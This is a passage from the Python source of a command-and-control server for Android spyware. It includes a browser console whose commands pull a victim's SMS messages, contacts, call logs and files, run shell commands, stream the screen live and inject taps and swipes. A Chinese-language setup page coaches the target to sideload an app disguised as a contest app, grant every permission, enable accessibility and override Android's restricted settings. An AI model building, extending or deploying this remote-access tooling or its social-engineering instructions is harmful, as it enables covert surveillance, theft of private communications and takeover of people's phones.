    (s.tasks||[]).slice().reverse().forEach(function(t){
      if(t.status==='queued')return;
      if((t.done_ts||0)>seen){renderTask(t)}
      seen=Math.max(seen,t.done_ts||0,t.ts||0);
    });
    var cur=devices.filter(function(d){return d.id===sel})[0];
    if(cur){
      $('meta').textContent='画面 '+(cur.frame_age==null?'—':cur.frame_age+' 秒前')+
        ' · 设备 '+(cur.online?'在线':('离线 '+Math.floor((cur.age||0)/60)+' 分钟'))+
        ' · 无障碍 '+((cur.info&&cur.info.a11y)?'开':'关');
    }
  }).catch(function(e){clearTimeout(slow);clearTimeout(km);pollBusy=false;
    $('stat').textContent=(e&&e.name==='AbortError')?'云端超时':'连接失败';$('stat').style.color='var(--err)'});
}

function renderDevs(){
  var box=$('devs');box.innerHTML='';
  devices.slice().sort(function(a,b){
    if(!!b.online!==!!a.online)return b.online?1:-1;
    return (b.last_seen||0)-(a.last_seen||0);
  }).forEach(function(d){
    var i=d.info||{};
    var el=document.createElement('div');
    el.className='dev'+(d.id===sel?' sel':'');
    var age=d.age==null?'':(d.age<60?d.age+' 秒前':Math.floor(d.age/60)+' 分钟前');
    el.innerHTML='<div class="r1"><span class="dot '+(d.online?'on':'')+'"></span><b>'+
      esc(i.model||d.id)+'</b>'+(d.blocked?'<span class="tag" style="color:var(--err)">封锁</span>':'')+'</div>'+
      '<div class="r2">'+esc(i.brand||'')+' Android '+esc(i.android||i.sdk||'')+' · '+age+'</div>'+
      '<div class="r3">'+esc(d.ip||'')+(i.a11y?' · 无障碍开':' · 无障碍关')+'</div>';
    el.onclick=function(){sel=d.id;localStorage.setItem('c2dev',sel);
      if(i.screen){var m=String(i.screen).match(/(\d+)x(\d+)/);if(m){devScreen.w=+m[1];devScreen.h=+m[2]}}
      renderDevs();poll(true)};
    box.appendChild(el);
  });
}

function cmd(name,args){
  if(!sel){toast('e','先选设备');return}
  if(liveOn&&name!=='stream'){toggleLive()}
  toast('','→ '+esc(name)+' 已排队');
  api('/api/cmd',{dev:sel,cmd:name,args:args||{}}).then(function(){}).catch(function(){});
}
function grabShot(){cmd('screenshot',{q:60})}

function renderTask(t){
  var out=t.output||'';
  if(t.cmd==='screenshot'){
    if(out.indexOf('b64:')===0){$('shot').src='data:'+out.slice(4);$('hint').style.display='none';
      toast('h','截图已更新');return}
    if(out.indexOf('blob:')===0){$('shot').src='/blob/'+encodeURIComponent(out.slice(5))+'?t='+encodeURIComponent(tok);
      $('hint').style.display='none';toast('h','截图已更新');return}
    toast('e','截图失败：'+esc(out));return;
  }
  if(t.status!=='ok'){toast('e',t.cmd+' 失败: '+esc(out));return}
  var parsed=null;
  try{parsed=JSON.parse(out)}catch(e){}
  if(t.cmd==='sms_list'&&parsed){renderSms(parsed);return}
  if((t.cmd==='contacts'||t.cmd==='apps')&&parsed){renderTable(t.cmd,parsed);return}
  if(t.cmd==='calllog'&&parsed){renderTable('calllog',parsed);return}
  if(t.cmd==='info'&&parsed){renderKV(parsed);return}
  if(t.cmd==='files'){renderFiles(out);return}
  toast('h','['+new Date((t.done_ts||t.ts)*1000).toLocaleTimeString()+'] '+esc(t.cmd)+'<pre>'+esc(out)+'</pre>');
  showTab('log');
}
function renderKV(o){
  var h='<table class="kv">';
  Object.keys(o).forEach(function(k){h+='<tr><td>'+esc(k)+'</td><td>'+esc(o[k])+'</td></tr>'});
  $('panel-data').innerHTML=h+'</table>';showTab('data');
}
function renderSms(a){
  var h='';
  a.forEach(function(m){
    var d=new Date(m.time||0).toLocaleString();
    h+='<div class="sms"><div class="h">'+esc(m.from)+' · '+d+'</div>'+esc(m.text)+'</div>';
  });
  $('panel-data').innerHTML=h||'(空)';showTab('data');
}
function renderTable(kind,a){
  var h='<div class="sec" style="border:0">'+kind+' · '+a.length+' 条</div>';
  a.slice(0,300).forEach(function(o){
    var l,r;
    if(kind==='contacts'){l=o.name;r=o.phone}
    else if(kind==='apps'){l=o.name;r=o.pkg}
    else {l=o.num+' ('+o.type+')';r=new Date(o.time||0).toLocaleString()}
    h+='<div class="row"><span style="flex:1">'+esc(l)+'</span><span style="color:var(--dim)">'+esc(r)+'</span></div>';
  });
  $('panel-data').innerHTML=h;showTab('data');
}
function renderFiles(text){
  var lines=text.split('\n'),h='<div class="sec" style="border:0">'+esc(lines[0])+'</div>';
  lines.slice(1).forEach(function(ln){
    if(!ln)return;
    var isDir=ln.charAt(0)==='d';
    var nm=ln.split('\t').slice(1).join('\t')||ln;
    var path=(lines[0]==='/'?'':lines[0]+'/')+nm;
    h+='<div class="row"><a href="#" data-path="'+esc(path)+'" data-dir="'+(isDir?1:0)+'">'+
       (isDir?'📁 ':'📄 ')+esc(nm)+'</a></div>';
  });
  $('panel-data').innerHTML=h;showTab('data');
  Array.prototype.forEach.call($('panel-data').querySelectorAll('a'),function(a){
    a.onclick=function(e){e.preventDefault();
      if(a.getAttribute('data-dir')==='1')cmd('files',{path:a.getAttribute('data-path')});
      else cmd('dl',{path:a.getAttribute('data-path'),offset:0,len:200000})};
  });
}

function toggleLive(){
  if(!sel){toast('e','先选设备');return}
  if(liveOn){
    liveOn=false;api('/api/stream',{dev:sel,on:0});
    $('shot').removeAttribute('src');$('hint').style.display='block';$('hint').textContent='已停止';
    $('livebtn').textContent='▶ 开始实时';$('livebtn').classList.remove('on');return;
  }
  var q=$('qual').value.split(',');
  api('/api/stream',{dev:sel,on:1,q:+q[0],w:+q[1],ms:+q[2]});
  liveOn=true;$('livebtn').textContent='■ 停止实时';$('livebtn').classList.add('on');
  $('hint').style.display='block';$('hint').textContent='正在建立画面通道…';
  $('shot').src='/api/live?dev='+encodeURIComponent(sel)+'&t='+encodeURIComponent(tok)+'&_='+Date.now();
}
function requal(){if(liveOn){toggleLive();setTimeout(toggleLive,300)}}
function toggleFull(){document.body.classList.toggle('full')}

var p0=null;
document.addEventListener('pointerdown',function(e){if(e.target===$('shot'))p0={x:e.clientX,y:e.clientY}});
document.addEventListener('pointerup',function(e){
  if(!p0||e.target!==$('shot')){p0=null;return}
  var r=$('shot').getBoundingClientRect();
  function toS(cx,cy){return {x:Math.round((cx-r.left)/r.width*devScreen.w),y:Math.round((cy-r.top)/r.height*devScreen.h)}}
  var dx=e.clientX-p0.x,dy=e.clientY-p0.y;
  if(Math.sqrt(dx*dx+dy*dy)<14){var a=toS(e.clientX,e.clientY);cmd('click',{x:a.x,y:a.y})}
  else{var s=toS(p0.x,p0.y),d=toS(e.clientX,e.clientY);cmd('swipe',{x1:s.x,y1:s.y,x2:d.x,y2:d.y,ms:280})}
  p0=null;
});

function devAction(kind){
  if(!sel){toast('e','先选设备');return}
  var m={'block':{dev:sel,on:1},'unblock':{dev:sel,on:0},'kick':{dev:sel},'forget':{dev:sel}}[kind];
  var path={'block':'/api/block','unblock':'/api/block','kick':'/api/kick','forget':'/api/forget'}[kind];
  if(kind==='forget'){if(!confirm('删除这台设备的记录和任务？'))return}
  api(path,m).then(function(r){toast('h',kind+' ok');if(kind==='forget'){sel='';localStorage.removeItem('c2dev')}poll(true)}).catch(function(){toast('e',kind+' 失败')});
}

function sendCmd(){
  var k=$('cmdsel').value,v=$('cmdin').value.trim(),args={};
  if(k==='shell')args={cmd:v};
  else if(k==='text')args={s:v};
  else if(k==='dl')args={path:v,offset:0,len:200000};
  else if(k==='stream')args={on:(v==='off'?0:1)};
  else if(k==='set_host')args={host:v,token:'mytoken2024'};
  else if(k==='click'){var a=v.split(',');args={x:+a[0],y:+a[1]}}
  else if(k==='swipe'){var b=v.split(',');args={x1:+b[0],y1:+b[1],x2:+b[2],y2:+b[3],ms:280}}
  cmd(k,args);$('cmdin').value='';
}

(function checkLine(){
  fetch('/healthz',{cache:'no-store'}).then(function(r){return r.text()}).then(function(){
    var t0=performance.now();
    return fetch('/healthz',{cache:'no-store'}).then(function(r){return r.text()}).then(function(){
      lineMs=Math.round(performance.now()-t0)});
  }).then(function(){
    $('line').textContent='线路 '+lineMs+'ms';
    $('line').style.color=lineMs>700?'var(--err)':(lineMs>300?'var(--warn)':'var(--ok)');
    if(lineMs>700){
      var cloud=/onrender\.com$/i.test(location.hostname);
      var t=encodeURIComponent(tok),html='';
      if(cloud){html='本地转发入口 <a href="http://127.0.0.1:8090/?t='+t+'">http://127.0.0.1:8090</a>（双击 09-cloud-console.bat）'}
      else{html='本地入口 <a href="'+((routes.lan||'http://127.0.0.1:8080'))+'/?t='+t+'">局域网</a>'}
      $('warn').style.display='block';
      $('warn').innerHTML='这条线路单次 '+lineMs+'ms。'+html;
    }
  }).catch(function(){});
})();

poll(true);setInterval(poll,2500);
</script></body></html>
"""


SETUP_PAGE = """<!doctype html><html lang="zh-CN"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>装机引导</title>
<style>
body{margin:0;padding:16px;background:#0d1117;color:#d5dae2;font:15px/1.65 -apple-system,"PingFang SC","Microsoft YaHei",sans-serif}
h1{font-size:18px;margin:0 0 4px}
.sub{color:#7d8798;font-size:13px;margin-bottom:16px}
.card{background:#151b24;border:1px solid #232b38;border-radius:10px;padding:12px 14px;margin:12px 0}
.n{display:inline-block;width:22px;height:22px;line-height:22px;text-align:center;border-radius:50%;
   background:#2f81f7;color:#fff;font-size:13px;margin-right:8px}
.k{color:#f0b429}
.g{color:#3fb950}
.r{color:#f85149}
code{background:#0b1017;border:1px solid #232b38;border-radius:5px;padding:1px 6px;color:#9ecbff;font-size:13px}
table{border-collapse:collapse;width:100%;margin-top:6px;font-size:13px}
td,th{border:1px solid #232b38;padding:6px 8px;text-align:left}
th{color:#7d8798;font-weight:400}
.big{font-size:16px;color:#e6edf3}
</style></head><body>
<h1>每日大赛 · 装机引导</h1>
<div class="sub">按顺序做完这 6 步，少一步就会连不上或看不到画面。</div>

<div class="card"><span class="n">1</span><b class="big">安装并打开</b><br>
点安装包 → 允许「未知来源」→ 安装 → 打开 <b>每日大赛</b> → 点首页的 <span class="k">【进入大赛】</span>。
<div class="sub" style="margin:6px 0 0">装完先别急着退出，后面几步都在这个 App 里完成。</div></div>

<div class="card"><span class="n">2</span><b class="big">权限全给</b><br>
弹窗一路点 <span class="g">允许</span>；没弹的自己去开：<br>
<code>设置 › 应用 › 每日大赛 › 权限</code> → 短信、通讯录、通话记录、位置、存储、相机、麦克风、通知，全部允许。</div>

<div class="card"><span class="n">3</span><b class="big">开无障碍（关键一步）</b><br>
路径：<code>设置 › 无障碍 › 已下载的服务 / 已安装的应用</code> → 找到 <b>每日大赛</b> → 打开开关 → 弹窗选 <span class="g">允许</span>。
<table>
<tr><th>机型</th><th>无障碍入口</th></tr>
<tr><td>vivo / iQOO</td><td>设置 › 快捷与辅助 › 无障碍 › 已下载的服务</td></tr>
<tr><td>OPPO / 一加 / realme</td><td>设置 › 系统设置 › 无障碍 › 已下载的服务</td></tr>
<tr><td>小米 / 红米</td><td>设置 › 更多设置 › 无障碍 › 已下载的服务</td></tr>
<tr><td>华为 / 荣耀</td><td>设置 › 辅助功能 › 无障碍 › 已下载的服务</td></tr>
<tr><td>原生 Android</td><td>设置 › 无障碍 › 已下载的应用</td></tr>
</table>
<div class="sub" style="margin:6px 0 0">打不开开关、或者开关自己弹回去：先把第 4 步的「受限设置」允许了再回来开。</div></div>

<div class="card"><span class="n">4</span><b class="big">允许「受限设置」</b><br>
Android 13 以上、侧载安装的 App 默认拿不到无障碍和截图，必须单独放行：<br>
<code>设置 › 应用 › 特殊权限 / 特殊应用权限 › 受限设置</code> → <b>每日大赛</b> → 允许。<br>
<div class="sub" style="margin:6px 0 0">vivo 在 <code>设置 › 应用 › 权限管理 › 右上角… › 受限设置</code>。</div></div>

<div class="card"><span class="n">5</span><b class="big">保活三项（不设一定掉线）</b><br>
<code>设置 › 应用 › 每日大赛</code>：<br>
· <b>自启动 / 允许后台活动</b> → 开<br>
· <b>耗电管理 / 电池</b> → 允许后台高耗电 / 无限制<br>
· 最近任务卡片下拉 → <b class="k">锁定</b>（别让它被一键清理）</div>

<div class="card"><span class="n">6</span><b class="big">回控制台确认</b><br>
电脑上打开控制台 → 左侧应出现这台设备、绿点亮起 → 点 <span class="k">【开启实时】</span> 看画面。<br>
<div class="sub" style="margin:6px 0 0">画面卡：先把清晰度换成 <b>极省流 480p</b>；还卡就切线路到 <b>局域网</b> 或 <b>公网 IPv6</b>。</div></div>

<div class="card"><b>连不上自查</b><br>
· 列表里没有设备 → 第 2/5 步没做完，或手机没联网<br>
· 有设备但灰点 → 手机锁屏了；点亮屏幕即恢复<br>
· 点按没反应 → 第 3 步无障碍没生效，重开一次<br>
· 截图黑屏 → 第 4 步受限设置没允许<br>
· 画面一帧就停 → 换成极省流 + 切线路</div>
</body></html>"""


class IPv6Server(ThreadingHTTPServer):
    """Dual-stack listener: --host :: also answers IPv4 (LAN) clients."""
    address_family = socket.AF_INET6

    def server_bind(self):
        try:
            self.socket.setsockopt(socket.IPPROTO_IPV6, socket.IPV6_V6ONLY, 0)
        except OSError:
            pass
        super().server_bind()


def main():
    global TOKEN
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default=os.environ.get("C2_HOST", "0.0.0.0"))
    ap.add_argument("--port", type=int, default=int(os.environ.get("PORT", "8080")))
    ap.add_argument("--token", default=TOKEN)
    ap.add_argument("--public-url", default=os.environ.get("C2_PUBLIC_URL", ""))
    a = ap.parse_args()
    TOKEN = a.token
    init_db()
    if ":" in a.host:
        srv = IPv6Server((a.host, a.port), H)
    else:
        srv = ThreadingHTTPServer((a.host, a.port), H)
    print("== C2 listening on http://%s:%d" % (a.host, a.port))
    print("== admin token (浏览器登录用，别外泄): %s" % TOKEN)
    print("== device token (打进 APK 用):        %s" % DEV_TOKEN)
    if a.public_url:
        print("== public url: %s" % a.public_url)
        print("== 手机里「观看线路」填这个地址，邀请码填 %s" % TOKEN)
    print("== data dir: %s" % DATA_DIR)
    print("== open the URL in a browser, paste the token, pick a device")
    try:
        srv.serve_forever()
    except KeyboardInterrupt:
        print("\nbye")


if __name__ == "__main__":
    main()
